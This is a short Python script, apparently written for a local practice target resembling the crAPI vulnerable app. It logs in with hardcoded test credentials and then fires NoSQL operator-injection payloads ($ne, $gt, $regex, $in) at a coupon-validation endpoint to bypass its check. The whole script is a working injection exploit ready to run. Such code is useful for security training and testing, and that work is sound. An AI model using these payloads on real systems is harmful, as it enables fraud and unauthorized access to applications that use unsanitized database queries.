import json, urllib.request
BASE = "http://127.0.0.1:8888"
def post(path, body, token=None):
    h = {"Content-Type": "application/json", "Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h, method="POST")
    with urllib.request.urlopen(r, timeout=10) as resp: return resp.status, resp.read().decode()
tok = json.loads(post("/identity/api/auth/login", {"email": "teste@teste.com", "password": "!123Qwerty"})[1])["token"]
for payload in [{"$ne": None}, {"$gt": ""}, {"$regex": ".*"}, {"$in": ["TRAC075"]}]:
    print(payload, "->", post("/community/api/v2/coupon/validate-coupon", {"coupon_code": payload}, tok))
